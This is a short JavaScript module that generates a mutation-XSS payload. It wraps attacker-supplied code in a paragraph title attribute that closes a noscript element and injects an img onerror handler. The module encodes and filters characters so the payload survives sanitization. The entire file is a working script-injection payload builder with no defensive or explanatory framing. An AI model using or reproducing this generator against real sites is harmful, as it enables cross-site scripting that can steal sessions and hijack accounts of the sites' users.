// Build an inline mXSS payload that runs CODE after the noscript breakout.
// CODE must not contain: raw double quotes (encoded as &quot;), single quotes, '&', or '</noscript'.
function buildInline(code) {
  if (/['&]/.test(code)) throw new Error('code must not contain single quotes or ampersands');
  if (/<\/noscript/i.test(code)) throw new Error('code must not contain </noscript');
  const encoded = code.replace(/"/g, '&quot;');
  return '<p title="</noscript><img src=x onerror=\'' + encoded + '\'>">';
}
module.exports = { buildInline };
